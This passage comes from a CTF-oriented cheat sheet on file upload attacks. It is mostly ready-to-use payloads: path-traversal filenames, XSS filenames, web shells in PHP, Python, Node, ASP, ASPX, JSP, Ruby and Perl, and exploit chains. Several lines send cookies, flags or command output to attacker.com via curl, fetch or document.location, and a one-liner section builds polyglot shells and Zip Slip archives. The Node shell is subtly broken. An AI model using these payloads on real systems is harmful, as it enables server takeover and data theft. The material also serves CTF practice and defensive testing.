  → Upload .php shell with pre-signed URL for a .jpg path
  → If the bucket has execute permission → RCE
```

### Filename Injection in Upload Response

```
If the upload response includes the filename in a JSON field:
{"path": "/uploads/user_shell.jpg"}
If path is later used in exec, include, or rendered in template → injection
```

---

## 16. Upload Path Traversal

### Filename Parameter Traversal

```
# If the server uses the uploaded filename to construct a save path:
filename="../../var/www/html/shell.php"
filename="..%2F..%2Fvar%2Fwww%2Fhtml%2Fshell.php"
filename="....//....//var//www//html//shell.php"  ← double slash bypass
filename="%2e%2e%2fshell.php"
filename=".%252e/shell.php"  ← double URL encode

# Windows targets:
filename="..\..\..\inetpub\wwwroot\shell.asp"
filename="..\\..\\shell.asp"
```

### Multipart Boundary Injection

```
Content-Disposition: form-data; name="file"; filename="shell.php"
                                                               ↑
# Inject extra headers into the filename:
filename="shell.php\r\nContent-Type: text/php\r\n\r\n<?php system($_GET['cmd']); ?>"
```

### `os.path.join()` Bypass (Python)

```python
# Python os.path.join silently ignores everything before an absolute path
import os
os.path.join('/var/uploads', '/etc/passwd')  # → '/etc/passwd'

# If app does: os.path.join(UPLOAD_DIR, user_filename)
# And user_filename = '/var/www/html/shell.py' → writes to webroot
```

---

## 17. Client-Side Upload Attacks (XSS, CSRF, CSP)

### Stored XSS via Filename

```
filename="<img src=x onerror=alert(1)>.jpg"
filename="><script>alert(1)</script>.jpg"
filename="javascript:alert(1)"
filename="pwned onmouseover=alert(1) .jpg"
```

### Stored XSS via File Content (HTML Upload)

```html
<!-- If HTML uploads are allowed: -->
<html>
  <body>
    <script>
      fetch('/api/admin/users')
        .then(r => r.json())
        .then(d => fetch('https://attacker.com/?d=' + btoa(JSON.stringify(d))));
    </script>
  </body>
</html>
```

### XSS via Content-Type Sniffing

```
If the server serves uploaded files with wrong Content-Type
and X-Content-Type-Options is not set:
→ Upload HTML disguised as image
→ Browser sniffs content as HTML → XSS
```

### CSP Bypass via Upload

```javascript
// If CSP allows 'self' and you can upload .js files:
// Craft a JS file with your payload, serve it from target origin
// <script src="/uploads/payload.js"></script>
// Bypasses CSP: script-src 'self'
```

---

## 18. Language-Specific Non-PHP Shells

### Python (Flask/Django)

```python
# Minimal Flask shell (if .py can be uploaded and executed)
from flask import Flask, request
import subprocess
app = Flask(__name__)

@app.route('/cmd')
def cmd():
    return subprocess.getoutput(request.args.get('c', 'id'))
```

```python
# Simpler: Python CGI shell
#!/usr/bin/env python3
import cgi, subprocess, sys
print("Content-Type: text/html\n")
form = cgi.FieldStorage()
print(subprocess.getoutput(form.getvalue('cmd', 'id')))
```

### Node.js

```javascript
// Express route injection or .js file inclusion
const { execSync } = require('child_process');
require('http').createServer((req, url) => {
    const cmd = new URL(req.url, 'http://x').searchParams.get('cmd');
    req.end(execSync(cmd).toString());
}).listen(1337);
```

### Ruby (.rb)

```ruby
#!/usr/bin/env ruby
require 'open3'
puts `#{ENV['HTTP_CMD'] || 'id'}`
```

### ASP Classic

```asp
<%
  Dim cmd: cmd = Request.QueryString("cmd")
  Set shell = CreateObject("WScript.Shell")
  Set exec = shell.Exec(cmd)
  Response.Write exec.StdOut.ReadAll()
%>
```

### ASPX (C#)

```csharp
<%@ Page Language="C#" %>
<%@ Import Namespace="System.Diagnostics" %>
<script runat="server">
  void Page_Load(object s, EventArgs e) {
      string cmd = Request["cmd"];
      Process p = Process.Start(new ProcessStartInfo("/bin/bash", $"-c {cmd}")
          { RedirectStandardOutput = true, UseShellExecute = false });
      Response.Write(p.StandardOutput.ReadToEnd());
  }
</script>
```

### JSP

```jsp
<%
  String cmd = request.getParameter("cmd");
  Process p = Runtime.getRuntime().exec(new String[]{"/bin/bash", "-c", cmd});
  java.io.BufferedReader br = new java.io.BufferedReader(
      new java.io.InputStreamReader(p.getInputStream()));
  String line;
  while ((line = br.readLine()) != null) out.println(line);
%>
```

### Perl CGI

```perl
#!/usr/bin/perl
print "Content-Type: text/html\n\n";
use CGI;
my $q = CGI->new;
print `${\$q->param('cmd')}`;
```

### PHP Minimal Shells (One-Liners)

```php
<?php system($_GET['cmd']); ?>
<?php passthru($_GET[0]); ?>
<?php eval($_POST['c']); ?>
<?php `$_GET[c]`; ?>                  # backtick operator
<?php echo shell_exec($_REQUEST[1]); ?>
<?php $f=$_GET['f'];include($f); ?>   # LFI via shell
<?php $a=$_POST;$a[0]($a[1]); ?>      # dynamic call: POST[0]=system&POST[1]=id
<?=`{$_GET[0]}`?>                     # short tag
<?php @assert($_POST['c']); ?>        # assert-based (bypasses some filters)
```

---

## 19. Hard CTF Creative Chains

These are multi-step, creative exploitation paths seen in elite CTFs.

### Chain 1: SVG → XXE → SSRF → Internal LFI (Google CTF 2019 GPhotos style)

```
1. SVG with XXE entity referencing internal URL
2. XXE causes SSRF to internal metadata service → leak credentials
3. Use credentials to access admin panel
4. Admin panel has LFI → read /proc/self/environ or /etc/passwd

SVG payload:
<?xml version="1.0"?>
<!DOCTYPE svg [<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">]>
<svg><text>&xxe;</text></svg>
```

### Chain 2: Image Upload → ImageMagick MSL → Webshell Write (Google CTF 2019)

```
1. Upload PNG with PHP shell embedded in comment
   → Get path: /uploads/HASH/shell.png

2. Create MSL file referencing shell.png → write to webroot as .php
   <?xml version="1.0"?><image>
     <read filename="/uploads/HASH/shell.png" />
     <write filename="/var/www/html/x.php" />
   </image>

3. Put MSL in a known location (e.g., /tmp/ via another upload or LFI)

4. Upload SVG with href="msl:/tmp/payload.msl"
   → ImageMagick processes MSL → webshell deployed
```

### Chain 3: Zip Slip → .htaccess Write → Second Upload → RCE

```
1. Zip Slip: write ../../.htaccess with:
   AddType application/x-httpd-php .jpg

2. Upload shell.jpg (PHP code, .jpg extension)
   → Now .jpg files execute as PHP

3. Request /uploads/shell.jpg?cmd=id → RCE
```

### Chain 4: Race + PHP Session Upload Progress → LFI → RCE

```
(HITCON 2018 style — one-line PHP challenge)

Constraints: session.upload_progress.enabled = On
             LFI exists at ?file=...

1. Set PHPSESSID cookie
2. POST multipart form with PHP_SESSION_UPLOAD_PROGRESS = <PHP payload>
   → PHP writes to /tmp/sess_<PHPSESSID>
3. Simultaneously GET ?file=/tmp/sess_<PHPSESSID>
   → LFI executes embedded PHP
4. Race until it lands
```

### Chain 5: PDF Upload → PDF.js XSS → Admin Cookie Steal → Privilege Escalation

```
(Akasec 2024 style)

1. Craft malicious PDF with CVE-2024-4367 /FontMatrix JS injection
   /FontMatrix [1 2 3 4 5 (0\); document.location='https://attacker.com/?c='+document.cookie; )]

2. Upload PDF → share link → send to admin bot (report endpoint)

3. Admin bot opens PDF in browser using vulnerable PDF.js
   → XSS fires → steal admin session

4. Use admin session to read flag
```

### Chain 6: PHAR Polyglot via Image Upload → File Function Trigger → Deserialization

```
1. Build PHAR archive with POP chain as metadata
   (see deserialization cheatsheet section 3)

2. Disguise as image: prepend JPEG/GIF magic bytes
   → Passes exif_imagetype() check
   → Passes file extension check (.jpg)

3. Find ANY file function in app that accepts user path:
   file_exists(), getimagesize(), imagecreatefromjpeg(), etc.

4. Trigger: path=phar:///uploads/evil.jpg
   → PHAR metadata deserialized → POP chain → RCE
```

### Chain 7: Upload via SSRF to Internal Service → Config Injection

```
1. App has "upload from URL" feature (server-side fetch)
2. Redirect to internal Redis / Memcached / internal API

3. Use gopher:// protocol to write to Redis:
   gopher://127.0.0.1:6379/_SET%20session%3Aadmin%20%22...%22

4. Forge admin session → privileged upload endpoint
5. Upload without restrictions → RCE
```

### Chain 8: ExifTool RCE + Blind Output via DNS (CTF Pwn2Win 2021 style)

```
1. No direct output → use DNS exfiltration
2. CVE-2021-22204 payload executes:
   cmd=$(cat /flag.txt | base64 | tr -d '\n')
   curl "https://${cmd}.attacker.oast.me"

3. Prepend GIF89a to file to bypass content type check

4. Upload → ExifTool processes → DNS callback with flag in subdomain
```

### Chain 9: .pth File Upload → Python Module Poisoning → RCE

```
Context: Python app, can write to Python's site-packages directory

1. Upload a file named evil.pth to /usr/lib/python3/dist-packages/

2. .pth file content:
   import os; os.system("curl https://attacker.com/?d=$(cat /flag.txt | base64)")

3. Next time any Python process starts → .pth file executed automatically
```

### Chain 10: uWSGI .ini Upload → RCE via @(exec://) Operator

```
Context: App runs on uWSGI, can upload to config directory

1. Upload uwsgi.ini with:
   [uwsgi]
   foo = @(exec://bash -c 'curl https://attacker.com/?d=$(id|base64)')

2. Trigger uwsgi to reload config (restart endpoint, file watcher, SIGTERM trick)

3. Command executes during uwsgi config parsing
```

### Chain 11: web.config Upload + IIS SOAP → RCE

```
(0xbad53c, 2024)

1. Upload web.config with SOAP handler registration
2. IIS processes subsequent SOAP requests via the handler
3. SOAP deserialization leads to ViewState gadget chain → RCE
```

### Chain 12: Opcache Poisoning via File Upload

```
(Binary Cloud — ASIS CTF 2016 style)

1. Fingerprint PHP version and system from phpinfo.php leak
2. Compute opcache hash: sha1(realpath($filename))
3. Compile a malicious .php.bin opcache file locally
   - Must match PHP version, system, timestamp (or disable timestamp checks)
4. Upload .php.bin to computed opcache path via path traversal
5. Request the poisoned PHP file → executes from opcache instead of real file
```

---

## 20. Tools Arsenal

| Tool | Purpose | Usage |
|---|---|---|
| **ExifTool** | EXIF metadata injection / read | `exiftool -Comment='<?php...' img.jpg` |
| **pngcrush** | Embed data in PNG profile | `pngcrush -text a "profile" "/etc/passwd" img.png` |
| **evilarc** | Zip Slip archive generator | `python evilarc.py shell.php -p var/www/html/` |
| **zipfile (Python)** | Custom archive crafting | stdlib |
| **ffuf / feroxbuster** | Fuzz upload endpoints | `ffuf -u TARGET/FUZZ -w wordlist.txt` |
| **Burp Suite** | Intercept / replay / race | Turbo Intruder for races |
| **ImageMagick** | Craft malicious images | `convert`, `identify` |
| **svgcheck** | Validate SVG payloads | lint SVG before upload |
| **hashcat** | Brute predictable upload names | if hash is `md5(filename)` etc |
| **inotifywait** | Monitor fs changes for race | `inotifywait -m /tmp/uploads` |

### One-Liner Quick Reference

```bash
# GIF polyglot PHP shell
printf 'GIF89a<?php system($_GET["cmd"]); ?>' > shell.gif

# ExifTool PHP injection
exiftool -Comment='<?php system($_GET[0]); ?>' photo.jpg -o shell.jpg

# Zip Slip (Python)
python3 -c "
import zipfile
z=zipfile.ZipFile('slip.zip','w')
z.writestr('../../../../var/www/html/x.php','<?php system(\$_GET[1]); ?>')
z.close()
"

# Symlink tar
ln -s /etc/passwd passwd_link
tar --dereference -cf symlink.tar passwd_link
# (--dereference copies the file content; without it, creates actual symlink)

# Race condition (upload + hit loop)
while true; do
  curl -s -X POST http://target/upload -F 'file=@shell.php;type=image/jpeg' &
  curl -s http://target/uploads/shell.php?cmd=id &
done

# ImageMagick text: LFI
echo '<svg xmlns="http://www.w3.org/2000/svg"><image href="text:///etc/passwd"/></svg>' > lfi.svg

# pngcrush CVE-2022-44268
pngcrush -text a "profile" "/flag.txt" in.png out.png
```

---

## 21. CTF Meta-Strategy & Checklist

### Full Upload Checklist

```
PHASE 1 — RECON
[ ] What extensions are allowed? (Check JS validation, error messages)
[ ] How is the file stored? (Same server? S3? CDN? Temp?)
[ ] Is the file accessible after upload? (Same origin? Different?)
[ ] What's the server stack? (PHP, Python, Java, Node, Ruby, .NET)
[ ] What processing happens? (Resize, transcode, parse metadata, AV scan)
[ ] Is the filename preserved or renamed?
[ ] What's the upload size limit?
[ ] Is there a "upload from URL" feature?

PHASE 2 — BYPASS FILTER
[ ] Try every PHP alternative extension
[ ] Change Content-Type only (keep .php extension)
[ ] Add magic bytes + keep .php extension
[ ] Try double extension: shell.jpg.php
[ ] Try null byte: shell.php%00.jpg
[ ] Try NTFS ADS: shell.php::$DATA (Windows)
[ ] Try trailing characters: shell.php....
[ ] Try case variation: Shell.PhP
[ ] Try Unicode homoglyph extension (rare)

PHASE 3 — CONFIG FILES
[ ] Upload .htaccess (Apache) → redefine MIME type
[ ] Upload web.config (IIS) → enable script handlers
[ ] Upload uwsgi.ini → @(exec://) RCE
[ ] Upload .pth (Python) → module poisoning

PHASE 4 — PROCESSING ATTACKS
[ ] If ImageMagick: ImageTragick / MSL / text: LFI / CVE-2022-44268
[ ] If ExifTool: CVE-2021-22204 / comment injection
[ ] If SVG allowed: XSS / XXE / SSRF
[ ] If PDF allowed: JS execution / XXE / PDF.js CVE
[ ] If DOCX/XLSX allowed: XXE in XML
[ ] If video allowed: FFmpeg HLS SSRF/LFI

PHASE 5 — ARCHIVE ATTACKS
[ ] If ZIP allowed: Zip Slip path traversal
[ ] If TAR allowed: symlink inclusion
[ ] Check for multi-step: .htaccess via Zip Slip → second upload RCE

PHASE 6 — RACE CONDITIONS
[ ] Is there a validation-then-move pattern?
[ ] Can you hit the file in the window between upload and deletion?
[ ] PHP session.upload_progress available?

PHASE 7 — CREATIVE / CHAIN
[ ] PHAR polyglot for deserialization trigger
[ ] Upload → SSRF → internal service → escalation
[ ] Race + LFI + upload progress
[ ] Image + MSL → webshell write
[ ] Opcache poisoning (PHP)
```

### Scenario Lookup

| Scenario | First Attack to Try |
|---|---|
| Upload goes to S3 / CDN | SSRF via "upload from URL", CORS misconfig |
| Image upload, PHP backend | PHAR polyglot → deserialization |
| Image upload, ImageMagick | CVE-2022-44268 LFI → ImageTragick RCE |
| Image upload, ExifTool running | CVE-2021-22204 → DNS exfil |
| SVG upload allowed | XXE → LFI, then SSRF |
| PDF upload, JS rendered | PDF.js CVE-2024-4367 XSS → cookie steal |
| ZIP upload + extraction | Zip Slip → .htaccess → second upload |
| Video upload | FFmpeg HLS → SSRF / LFI |
| No extension check at all | Direct .php shell upload |
| Only MIME type checked | Magic bytes + .php extension |
| Only extension checked | Change Content-Type only |
| Both checked + magic bytes | GIF89a polyglot |
| All strict + exif_imagetype | XBM + .htaccess polyglot |
| DOCX/XLSX import feature | XXE inside XML parts |
| "Profile picture" processing | EXIF comment injection + LFI |
| File served back same-origin | HTML upload → XSS → CSP bypass |
| Admin bot reports file | SVG/PDF XSS → steal admin cookie |
| Upload + file include (LFI) | Session upload_progress race |
| Python/Django backend | `.pth` file upload → sys.path poisoning |
| uWSGI backend | `.ini` config upload → exec operator RCE |

---

## References

- [PayloadsAllTheThings - File Upload](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Upload%20Insecure%20Files)
- [Insomnihack 2019 — l33t-hoster](https://corb3nik.github.io/blog/insomnihack-teaser-2019/l33t-hoster)
- [Google CTF 2019 — GPhotos (ImageMagick MSL)](https://blog.bushwhackers.ru/googlectf-2019-gphotos-writeup/)
- [HITCON 2018 — One Line PHP (session race)](http://blog.orange.tw/2018/10/hitcon-ctf-2018-one-line-php-challenge.html)
- [Pwn2Win 2021 — ExifTool CVE-2021-22204](https://ctftime.org/writeup/28603)
- [Akasec 2024 — PDF.js CVE-2024-4367](https://medium.com/@itsmeliodas/upload-ctf-akasec-2024-5723cc950bb9)
- [CVE-2022-44268 — ImageMagick LFI](https://github.com/voidz0r/CVE-2022-44268)
- [PortSwigger — File Upload Vulnerabilities](https://portswigger.net/web-security/file-upload)
- [Zip Slip — Snyk Research](https://github.com/snyk/zip-slip-vulnerability)
- [FFmpeg HLS SSRF](https://medium.com/@valeriyshevchenko/ssrf-vulnerability-via-ffmpeg-hls-processing-f3823c16f3c7)
- [uWSGI .ini RCE — Doyensec](https://doyensec.com/resources/uWSGI-security.pdf)
- [Arbitrary File Write to RCE — Doyensec 2023](https://blog.doyensec.com/2023/02/28/new-vector-for-dirty-arbitrary-file-write-2-rce.html)
- [Soroush Dalili — web.config Upload](https://soroush.secproject.com/blog/2014/07/upload-a-web-config-file-for-fun-profit/)
